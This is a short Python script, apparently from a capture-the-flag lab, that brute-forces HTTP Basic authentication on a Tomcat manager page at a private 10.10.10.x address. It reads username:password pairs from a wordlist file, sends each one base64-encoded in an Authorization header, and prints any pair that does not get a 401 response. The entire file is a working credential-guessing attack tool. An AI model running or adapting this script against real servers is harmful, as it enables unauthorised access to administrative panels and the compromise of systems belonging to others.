import requests
import base64

url = "http://10.10.10.128:8180/manager/html"


f = open("11.user-password-txt","r")

for cred in f:
    # print(cred.strip())
    encoded = base64.b64encode(cred.strip().encode())
    # print(encoded.decode())
    headers = {'Authorization': 'Basic ' + encoded.decode()}
    response = requests.get(url,headers=headers)
    if(int(response.status_code)!=401):
        print(cred.strip())

